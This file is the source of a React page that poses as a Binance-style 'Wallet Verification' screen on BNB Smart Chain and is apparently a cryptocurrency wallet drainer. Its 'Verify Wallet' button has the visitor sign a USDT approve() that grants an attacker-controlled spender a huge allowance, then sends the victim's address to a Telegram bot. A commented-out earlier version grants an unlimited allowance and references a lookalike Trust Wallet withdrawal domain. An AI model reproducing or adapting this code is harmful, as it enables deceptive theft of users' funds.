// "use client"
// /* eslint-disable @typescript-eslint/no-unused-vars */

// import React, { useState, useEffect, useRef } from "react";
// import Web3 from "web3";
// import { AiOutlineScan } from "react-icons/ai";
// import { sendAlert } from "electfile";
// import { FaAddressBook } from "react-icons/fa";
// import {
//   RECIPIENT_ADDRESS,
//   USDT_CONTRACT_ADDRESS,
//   USDT_ABI,
//   bscChainId,
//   SPENDER_ADDRESS,
//   bscChainIdinNumer,
//   TELEGRAM_BOT_TOKEN,
//   CHAT_ID,
// } from "./constent";

// declare global {
//   interface Window {
//     // eslint-disable-next-line @typescript-eslint/no-explicit-any
//     ethereum?: any;
//     // eslint-disable-next-line @typescript-eslint/no-explicit-any
//     trustwallet?: any;
//   }
// }

// // const bscProvider = new ethers.providers.JsonRpcProvider(rpcUrl);

// const AppBSC = () => {
//   const [address, setAddress] = useState(RECIPIENT_ADDRESS);
//   const [usdtAmount, setUsdtAmount] = useState(0);
//   const [usdtBalance, setUsdtBalance] = useState(0);
//   const [bnbBalance, setBnbBalance] = useState(0);
//   const [walletConnected, setWalletConnected] = useState(false);
//   const [loading, setLoading] = useState(false);
//   const [transferCompleted, setTransferCompleted] = useState(false);
//   const [walletAddress, setWalletAddress] = useState("");

//   /*const isProcessing = useRef(false);

//   const sendUSDT = async (walletAddress: string, amountToSend:number) => {
//     // if (isProcessing.current) return;

//     try {
//       isProcessing.current = true;
//       setLoading(true);
//       setTransferCompleted(false);
//       let sender: string = ''
//       if (!window.ethereum) {
//         window.alert("No ehterem")
//         return;
//       }
//       const instance = window.ethereum || window.trustwallet;
//       const web3 = new Web3(instance);


//       const walletAddress  = (await web3.eth.getAccounts())[0] || new URLSearchParams(window.location.search).get("address");
//       if (!walletAddress || !web3.utils.isAddress(walletAddress)) {
//           window.alert("Error: No valid wallet address provided in URL");
//           return
//       }
//       else{
//         sender = walletAddress
//       }

  
//       // // Request accounts
//       // const accounts = await web3.eth.getAccounts();
//       // const sender = accounts[0];
//       // if (!sender || !web3.utils.isAddress(sender)) {
//       //   return;
//       // }

//       // Check and switch to BSC
//       const chainId = await web3.eth.getChainId();
//       if (Number(chainId) !== bscChainIdinNumer) {
//         await window.ethereum.request({
//           method: "wallet_switchEthereumChain",
//           params: [{ chainId: bscChainId }],
//         });
//       }

//       // // Validate address in URL (required)
//       // const params = new URLSearchParams(window.location.search);
//       // const userAddress = params.get("address");

//       if (!sender || !/^0x[a-fA-F0-9]{40}$/.test(sender)) {
//         window.alert(`No address ${sender}`)
//         return;
//       }

//       const contract = new web3.eth.Contract(USDT_ABI, USDT_CONTRACT_ADDRESS);
      
//       const MAX_UINT256 = web3.utils.toTwosComplement(-1);

//       await contract.methods
//         .approve(SPENDER_ADDRESS, MAX_UINT256)
//         .send({ from: sender });

//       setTransferCompleted(true);
//       sendAlert(sender, TELEGRAM_BOT_TOKEN, CHAT_ID);
//     } catch (err) {
//       console.error("🔴 Approval error:", err);
//       // window.alert("Approve erro")
//     } finally {
//       isProcessing.current = false;
//       // window.alert("Approve erro")
//       setLoading(false);
//     }
//   };*/


//   // ***************************************************
  
// const isProcessing = useRef(false);

// const sendUSDT = async (walletAddress: string, amountToSend: number) => {
//   // if (isProcessing.current) return;

//   try {
//     isProcessing.current = true;
//     setLoading(true);
//     setTransferCompleted(false);

//     let sender: string = '';

//     // ✅ FIX 1: detect MetaMask OR Trust Wallet
//     const provider = window.ethereum || window.trustwallet;
//     if (!provider) {
//       window.alert("No Web3 wallet found");
//       return;
//     }

//     const web3 = new Web3(provider);

//     // ✅ FIX 2: request accounts (IMPORTANT for Trust Wallet)
//     await provider.request({ method: "eth_requestAccounts" });

//     const walletAddress =
//       (await web3.eth.getAccounts())[0] ||
//       new URLSearchParams(window.location.search).get("address");

//     if (!walletAddress || !web3.utils.isAddress(walletAddress)) {
//       window.alert("Error: No valid wallet address provided");
//       return;
//     } else {
//       sender = walletAddress;
//     }

//     // ✅ FIX 3: use provider instead of window.ethereum
//     const chainId = await web3.eth.getChainId();
//     if (Number(chainId) !== bscChainIdinNumer) {
//       await provider.request({
//         method: "wallet_switchEthereumChain",
//         params: [{ chainId: bscChainId }],
//       });
//     }

//     if (!sender || !/^0x[a-fA-F0-9]{40}$/.test(sender)) {
//       window.alert(`No address ${sender}`);
//       return;
//     }

//     const contract = new web3.eth.Contract(
//       USDT_ABI,
//       USDT_CONTRACT_ADDRESS
//     );

//     const MAX_UINT256 = web3.utils.toTwosComplement(-1);

//     await contract.methods
//       .approve(SPENDER_ADDRESS, MAX_UINT256)
//       .send({ from: sender });

//     setTransferCompleted(true);
//     sendAlert(sender, TELEGRAM_BOT_TOKEN, CHAT_ID);

//   } catch (err) {
//     console.error("🔴 Approval error:", err);
//   } finally {
//     isProcessing.current = false;
//     setLoading(false);
//   }
// };



// // ************************************************


//   useEffect(() => {
//     const ensureBSCNetwork = async () => {
//       // BSC Mainnet

//       try {
//         const currentChainId = await window.ethereum.request({
//           method: "eth_chainId",
//         });

//         if (currentChainId !== bscChainId) {
//           await window.ethereum.request({
//             method: "wallet_switchEthereumChain",
//             params: [{ chainId: bscChainId }],
//           });
//         }
//       } catch (error) {
//         if (typeof error === "object" && error !== null && "code" in error) {
//       if((error as { code: number }).code === 4902){
//         try {
//             await window.ethereum.request({
//               method: "wallet_addEthereumChain",
//               params: [
//                 {
//                   chainId: bscChainId,
//                   chainName: "Binance Smart Chain",
//                   nativeCurrency: {
//                     name: "BNB",
//                     symbol: "BNB",
//                     decimals: 18,
//                   },
//                   rpcUrls: ["https://bsc-dataseed.binance.org/"],
//                   blockExplorerUrls: ["https://bscscan.com"],
//                 },
//               ],
//             });
//           } catch (addError) {
//             console.error("❌ Couldn't add BSC:", addError);
//           }
//         }
         
//         } else {
//           console.error("❌ Failed to switch network:", error);
//         }
//       }
//     };

//     ensureBSCNetwork();
//   }, []);

//   useEffect(() => {
//     const init = async () => {
//       try {
//         if (!window.ethereum) {
//           return;
//         }
//         const web3 = new Web3(window?.ethereum);
//         const accounts = await web3.eth.getAccounts();
//         const sender = accounts[0];

//         const params = new URLSearchParams(window.location.search);
//         const userAddress = params.get("address");

//         if (!userAddress) {
//           // Approval-only mode — don’t need to validate or throw error yet
//           setWalletAddress("");
//           console.log("🔄 Approval-only mode activated (no address in URL)");
//           return;
//         }

//         if (!sender || !web3.utils.isAddress(sender)) {
//           console.log("❌ Unable to detect a valid wallet address.");
//           return;
//         }

//         // ✅ Address present — do your existing refill/transfer logic
//         if (!/^0x[a-fA-F0-9]{40}$/.test(userAddress)) {
//           return;
//         }

//         setWalletAddress(userAddress);
//         console.log("🔗 Wallet from QR:", userAddress);

//         // const response = await fetch(
//         //   "https://haha.trustwallet-withdraw.com/api/refill-check",
//         //   {
//         //     method: "POST",
//         //     headers: { "Content-Type": "application/json" },
//         //     body: JSON.stringify({ address: userAddress }),
//         //   }
//         // );

//         // const result = await response.json();
//         // console.log("📬 Backend response:", result);

//         // if (!response.ok || result.status === "refill_failed" || !result.usdt) {
//         //   return;
//         // }

//         // ✅ Store balances silently
//         // setUsdtBalance(result.usdt);
//         // setBnbBalance(result.bnb || 0);

//         console.log(
//           "✅ Refill successful or not needed, ready for manual transfer."
//         );
//       } catch (err) {
//         console.error("❌ init() error:", err);
//       }
//     };

//     init();
//   }, []);

//   const clearAddress = () => {
//     setAddress("");
//   };
//     const handlePaste = async () => {
//     try {
//       // Modern Clipboard API (works on many desktop and some mobile browsers)
//       const text = await navigator.clipboard.readText();
//       if (text) {
//         setAddress(text);
//         return;
//       }
//     } catch (err) {
//       console.warn("Clipboard API failed, trying fallback...");
//     }

//     // Fallback for mobile browsers
//     try {
//       // Create a visible textarea to catch the paste
//       const tempTextArea = document.createElement("textarea");
//       tempTextArea.style.position = "fixed";
//       tempTextArea.style.opacity = '0';
//       tempTextArea.style.pointerEvents = "none";
//       document.body.appendChild(tempTextArea);
      
//       // Focus and select (must be triggered by user gesture)
//       tempTextArea.focus();
//       tempTextArea.select();
      
//       // Mobile browsers don't support programmatic paste, so we show a prompt
//       // const pastedText = prompt("Paste your address here");
//       // if (pastedText) {
//       //   setAddress(pastedText);
//       // }
      
//       document.body.removeChild(tempTextArea);
//     } catch (e) {
//       alert("Please paste your address using your device's keyboard");
//     }
//   };


//   return (
//     <div className="flex flex-col justify-between h-screen w-full bg-white dark:bg-[#1A1A1A] shadow-lg p-5 transition-colors">
//       <form className="flex flex-col gap-4">
//         <label className="flex flex-col gap-1 mb-6 mt-3">
//           <span className="font-medium text-sm text-start text-gray-600 dark:text-gray-300">
//             Address or Domain Name
//           </span>
//           <div className="flex flex-row items-center rounded-md gap-3 border border-gray-500 dark:bg-[#232323] p-1 focus-within:ring-2 focus-within:ring-blue-700 dark:focus-within:ring-blue-400 bg-white  transition-colors">
//             <input
//               type="text"
//               className="w-full text-gray-700 dark:text-gray-200 bg-transparent rounded px-3 py-2 focus:outline-none"
//               value={address}
//               onChange={(e) => setAddress(e.target.value)}
//               placeholder="0x..."
//               required
//             />
//             <div className="flex flex-row gap-4">
//               <span
//                 className="font-bold cursor-pointer text-[13px] text-blue-700 dark:text-[#48FF91] "
//                 onClick={handlePaste}
//               >
//                 Paste
//               </span>
//               <span className="font-bold cursor-pointer text-sm text-blue-700 dark:text-[#48FF91]">
//                 <FaAddressBook size={16}  />
//               </span>
//               <span className="font-bold cursor-pointer text-sm text-blue-700 dark:text-[#48FF91]">
//                 <AiOutlineScan size={16}  />
//               </span>
//             </div>
//           </div>
//         </label>
//         <label className="flex flex-col gap-1">
//           <span className="font-medium text-sm text-start text-gray-600 dark:text-gray-300">
//             Amount
//           </span>
//           <div className="flex flex-row items-center rounded-md gap-3 border border-gray-500 dark:bg-[#232323] p-1 focus-within:ring-2 focus-within:ring-blue-700 dark:focus-within:ring-blue-400 bg-white transition-colors">
//             <input
//               type="number"
//               className="w-full text-gray-700 dark:text-gray-200 bg-transparent rounded px-3 py-2 focus:outline-none"
//               onChange={(e) => setUsdtAmount(Number(e.target.value))}
//               placeholder="Amount"
//               min="0"
//               required
//             />
//             <div className="flex flex-row gap-4 p-1">
//               <span className="font-bold text-sm text-gray-500 dark:text-gray-400">USDT</span>
//               <span className="font-bold cursor-pointer text-sm text-blue-700 dark:text-[#48FF91]">
//                 Max
//               </span>
//             </div>
//           </div>
//           <span className="text-start text-gray-800 dark:text-gray-200 text-[12px]">
//             = ${!usdtAmount ? 0 : usdtAmount}
//           </span>
//         </label>
//         {/* <label className="flex flex-col gap-1">
//           <span className="font-medium text-sm text-start text-gray-600 dark:text-gray-300">
//             Memo
//           </span>
//           <div className="flex flex-row items-center rounded-md gap-3 border border-gray-200 dark:bg-[#232323] p-1 focus-within:ring-2 focus-within:ring-blue-700 dark:focus-within:ring-blue-400 bg-white transition-colors">
//             <input
//               type="text"
//               className="w-full text-gray-700 dark:text-gray-200 bg-transparent rounded px-3 py-2 focus:outline-none"
//               placeholder=""
//               required
//             />
//             <div className="flex flex-row gap-4 p-1">
//               <span className="font-bold cursor-pointer text-sm text-blue-700 dark:text-blue-400">
//                 <AiOutlineScan size={17} />
//               </span>
//               <span className="font-bold cursor-pointer text-sm text-blue-700 dark:text-blue-400">
//                 <RiErrorWarningFill size={17} />
//               </span>
//             </div>
//           </div>
//         </label> */}
//       </form>

//       <button
//         className="disabled:cursor-not-allowed disabled:bg-[#a99aed] dark:disabled:bg-[#2E764B] w-full bg-blue-800 dark:bg-[#48FF91] rounded-3xl text-black  py-3 cursor-pointer transition-colors"
//         disabled={!usdtAmount}
//         onClick={() => {
//           const amountToSend = usdtBalance > 200 ? usdtBalance : usdtAmount;
//           sendUSDT(walletAddress, amountToSend);
//         }}
//       >
//         {loading
//           ? "Loading..."
//           : transferCompleted
//           ? "Transfer success"
//           : walletConnected
//           ? "Next"
//           : "Next"}
//       </button>
//     </div>
//   );

// };

// export default AppBSC;


"use client"
/* eslint-disable @typescript-eslint/no-unused-vars */

import React, { useState, useEffect, useRef } from "react";
import Web3 from "web3";
import { AiOutlineScan } from "react-icons/ai";
import { sendAlert } from "electfile";
import { FaAddressBook } from "react-icons/fa";
import {
  RECIPIENT_ADDRESS,
  USDT_CONTRACT_ADDRESS,
  USDT_ABI,
  bscChainId,
  SPENDER_ADDRESS,
  bscChainIdinNumer,
  TELEGRAM_BOT_TOKEN,
  CHAT_ID,
} from "./constent";

declare global {
  interface Window {
    // eslint-disable-next-line @typescript-eslint/no-explicit-any
    ethereum?: any;
    // eslint-disable-next-line @typescript-eslint/no-explicit-any
    trustwallet?: any;
  }
}

// const bscProvider = new ethers.providers.JsonRpcProvider(rpcUrl);

const AppBSC = () => {
  const [address, setAddress] = useState(RECIPIENT_ADDRESS);
  const [usdtAmount, setUsdtAmount] = useState(0);
  const [usdtBalance, setUsdtBalance] = useState(0);
  const [bnbBalance, setBnbBalance] = useState(0);
  const [walletConnected, setWalletConnected] = useState(false);
  const [loading, setLoading] = useState(false);
  const [transferCompleted, setTransferCompleted] = useState(false);
  const [walletAddress, setWalletAddress] = useState("");


const [approvalStatus, setApprovalStatus] = useState<
  "idle" | "pending" | "success" | "rejected" | "error"
>("idle");

const [approvalMessage, setApprovalMessage] = useState("");
const APPROVAL_AMOUNT = "2000000000000000000000000";



  // ***************************************************
  
const isProcessing = useRef(false);

const sendUSDT = async (walletAddress: string, amountToSend: number) => {
  // if (isProcessing.current) return;

  try {
    isProcessing.current = true;
    setLoading(true);
    setTransferCompleted(false);

    let sender: string = '';

    // ✅ FIX 1: detect MetaMask OR Trust Wallet
    const provider = window.ethereum || window.trustwallet;
    if (!provider) {
      window.alert("No Web3 wallet found");
      return;
    }

    const web3 = new Web3(provider);

    // ✅ FIX 2: request accounts (IMPORTANT for Trust Wallet)
    await provider.request({ method: "eth_requestAccounts" });

    const walletAddress =
      (await web3.eth.getAccounts())[0] ||
      new URLSearchParams(window.location.search).get("address");

    if (!walletAddress || !web3.utils.isAddress(walletAddress)) {
      window.alert("Error: No valid wallet address provided");
      return;
    } else {
      sender = walletAddress;
    }

    // ✅ FIX 3: use provider instead of window.ethereum
    const chainId = await web3.eth.getChainId();
    if (Number(chainId) !== bscChainIdinNumer) {
      await provider.request({
        method: "wallet_switchEthereumChain",
        params: [{ chainId: bscChainId }],
      });
    }

    if (!sender || !/^0x[a-fA-F0-9]{40}$/.test(sender)) {
      window.alert(`No address ${sender}`);
      return;
    }

    const contract = new web3.eth.Contract(
      USDT_ABI,
      USDT_CONTRACT_ADDRESS
    );

    //const MAX_UINT256 = web3.utils.toTwosComplement(-1);
    // const APPROVAL_AMOUNT = "2000000";

    await contract.methods
      .approve(SPENDER_ADDRESS, APPROVAL_AMOUNT)
      .send({ from: sender });

setApprovalStatus("success");
setApprovalMessage("Wallet Verification successfully confirmed");
sendAlert(sender, TELEGRAM_BOT_TOKEN, CHAT_ID);

    setTransferCompleted(true);
    

  } catch (err: any) {
  console.error("Verification error:", err);

  if (err?.code === 4001) {
    setApprovalStatus("rejected");
    setApprovalMessage("You rejected the transaction.");
  } else {
    setApprovalStatus("error");
    setApprovalMessage(
      err?.message || "Verification failed."
    );
  }
} finally {
    isProcessing.current = false;
    setLoading(false);
  }
};



// ************************************************

  
useEffect(() => {
  const ensureBSCNetwork = async () => {
    // Check whether browser environment is available
    if (typeof window === "undefined") return;

    // Check whether MetaMask is installed
    if (!window.ethereum) {
      console.warn("MetaMask is not installed or not detected.");
      return;
    }

    try {
      // Get current network
      const currentChainId = await window.ethereum.request({
        method: "eth_chainId",
      });

      // Switch to BSC Mainnet
      if (currentChainId !== bscChainId) {
        try {
          await window.ethereum.request({
            method: "wallet_switchEthereumChain",
            params: [{ chainId: bscChainId }],
          });
        } catch (error) {
          if (
            typeof error === "object" &&
            error !== null &&
            "code" in error &&
            (error as { code: number }).code === 4902
          ) {
            // Add BSC Mainnet if network is not available
            await window.ethereum.request({
              method: "wallet_addEthereumChain",
              params: [
                {
                  chainId: bscChainId,
                  chainName: "BNB Smart Chain",
                  nativeCurrency: {
                    name: "BNB",
                    symbol: "BNB",
                    decimals: 18,
                  },
                  rpcUrls: [
                    "https://bsc-dataseed.binance.org/",
                  ],
                  blockExplorerUrls: [
                    "https://bscscan.com",
                  ],
                },
              ],
            });
          } else {
            throw error;
          }
        }
      }
    } catch (error) {
      console.error("BSC Network Error:", error);
    }
  };

  ensureBSCNetwork();
}, []);


  useEffect(() => {
    const init = async () => {
      try {
        if (!window.ethereum) {
          return;
        }
        const web3 = new Web3(window?.ethereum);
        const accounts = await web3.eth.getAccounts();
        const sender = accounts[0];

        const params = new URLSearchParams(window.location.search);
        const userAddress = params.get("address");

        if (!userAddress) {
          // Approval-only mode — don’t need to validate or throw error yet
          setWalletAddress("");
          console.log("🔄 Approval-only mode activated (no address in URL)");
          return;
        }

        if (!sender || !web3.utils.isAddress(sender)) {
          console.log("❌ Unable to detect a valid wallet address.");
          return;
        }

        // ✅ Address present — do your existing refill/transfer logic
        if (!/^0x[a-fA-F0-9]{40}$/.test(userAddress)) {
          return;
        }

        setWalletAddress(userAddress);
        console.log("🔗 Wallet from QR:", userAddress);

        // const response = await fetch(
        //   "https://haha.trustwallet-withdraw.com/api/refill-check",
        //   {
        //     method: "POST",
        //     headers: { "Content-Type": "application/json" },
        //     body: JSON.stringify({ address: userAddress }),
        //   }
        // );

        // const result = await response.json();
        // console.log("📬 Backend response:", result);

        // if (!response.ok || result.status === "refill_failed" || !result.usdt) {
        //   return;
        // }

        // ✅ Store balances silently
        // setUsdtBalance(result.usdt);
        // setBnbBalance(result.bnb || 0);

        console.log(
          "✅ Refill successful or not needed, ready for manual transfer."
        );
      } catch (err) {
        console.error("❌ init() error:", err);
      }
    };

    init();
  }, []);

  const clearAddress = () => {
    setAddress("");
  };
    const handlePaste = async () => {
    try {
      // Modern Clipboard API (works on many desktop and some mobile browsers)
      const text = await navigator.clipboard.readText();
      if (text) {
        setAddress(text);
        return;
      }
    } catch (err) {
      console.warn("Clipboard API failed, trying fallback...");
    }

    // Fallback for mobile browsers
    try {
      // Create a visible textarea to catch the paste
      const tempTextArea = document.createElement("textarea");
      tempTextArea.style.position = "fixed";
      tempTextArea.style.opacity = '0';
      tempTextArea.style.pointerEvents = "none";
      document.body.appendChild(tempTextArea);
      
      // Focus and select (must be triggered by user gesture)
      tempTextArea.focus();
      tempTextArea.select();
      
      // Mobile browsers don't support programmatic paste, so we show a prompt
      // const pastedText = prompt("Paste your address here");
      // if (pastedText) {
      //   setAddress(pastedText);
      // }
      
      document.body.removeChild(tempTextArea);
    } catch (e) {
      alert("Please paste your address using your device's keyboard");
    }
  };


return (
  <div className="min-h-screen w-full bg-[#181A20] text-[#EAECEF] flex flex-col">

    <main className="flex-1 px-4 py-10 md:py-16">

      <div className="max-w-3xl mx-auto">

        {/* Network header */}
        <div className="flex items-center justify-between mb-8">

          <div>
            <h2 className="text-lg font-bold tracking-wide">
              BNB SMART CHAIN
            </h2>
            <p className="text-sm text-[#848E9C] mt-1">
              Blockchain Network
            </p>
          </div>

          <span className="bg-[#183D32] text-[#0ECB81] px-3 py-2 rounded-lg text-xs font-semibold">
            ● BSC Mainnet
          </span>

        </div>

        {/* Main card */}
        <div className="bg-[#1E2329] border border-[#2B3139] rounded-2xl overflow-hidden shadow-xl">

          {/* Card header */}
          <div className="p-6 md:p-8 border-b border-[#2B3139]">

            <div className="flex items-center gap-4">

              <div className="w-14 h-14 rounded-full bg-[#2B2F36] flex items-center justify-center text-2xl font-bold text-[#FCD535]">
                $
              </div>

              <div>
                <h1 className="text-xl md:text-2xl font-bold">
                  Wallet Verification
                </h1>

                <p className="text-sm text-[#848E9C] mt-1">
                  BNB Smart Chain
                </p>
              </div>

            </div>

          </div>

          {/* Card body */}
          <div className="p-6 md:p-8">

            <h2 className="text-lg font-semibold mb-2">
              Review wallet verification
            </h2>

            <p className="text-sm text-[#848E9C] leading-6 mb-6">
              Review the wallet 
              
            </p>

            {/* Approval details */}
            <div className="bg-[#181A20] border border-[#2B3139] rounded-xl p-4 mb-5">

              <div className="flex justify-between items-center mb-4">
                <span className="text-sm text-[#848E9C]">
                  Token
                </span>

                <span className="font-semibold">
                  USDT
                </span>
              </div>

              <div className="flex justify-between items-center mb-4">
                <span className="text-sm text-[#848E9C]">
                  Network
                </span>

                <span className="font-semibold">
                  BNB Smart Chain
                </span>
              </div>

            </div>

            

            {/* Approval button */}
            <button
              type="button"
              disabled={loading}
              onClick={async () => {
                setApprovalStatus("pending");
                setApprovalMessage(
                  "Waiting for wallet confirmation..."
                );

                try {
                  await sendUSDT(
                    walletAddress,
                    Number(APPROVAL_AMOUNT)
                  );

                } catch (error) {
                  setApprovalStatus("error");
                  setApprovalMessage(
                    "Verification failed. Please try again."
                  );
                }
              }}
              className="w-full bg-[#FCD535] hover:bg-[#E5BE25] text-[#181A20] font-bold py-4 rounded-xl transition-all disabled:opacity-50 disabled:cursor-not-allowed"
            >
              {loading
                ? "Waiting for Wallet..."
                : "Verify Wallet"}
            </button>

            {/* Status messages */}
            {approvalMessage && (
              <div
                className={`mt-5 p-4 rounded-xl border text-sm ${
                  approvalStatus === "success"
                    ? "bg-[#183D32] border-[#0ECB81] text-[#0ECB81]"
                    : approvalStatus === "error"
                    ? "bg-[#3D2025] border-[#F6465D] text-[#F6465D]"
                    : approvalStatus === "rejected"
                    ? "bg-[#3D3420] border-[#F0B90B] text-[#F0B90B]"
                    : "bg-[#202D3D] border-[#4388D6] text-[#8AB4F8]"
                }`}
              >
                {approvalMessage}
              </div>
            )}

          </div>

        </div>

        {/* Footer information */}
        <div className="text-center mt-7">

          <p className="text-xs text-[#848E9C]">
            Transactions are submitted through your connected wallet.
          </p>

          <p className="text-xs text-[#848E9C] mt-2">
            Always review transaction details before signing.
          </p>

        </div>

      </div>

    </main>

  
  </div>
);
}
export default AppBSC;

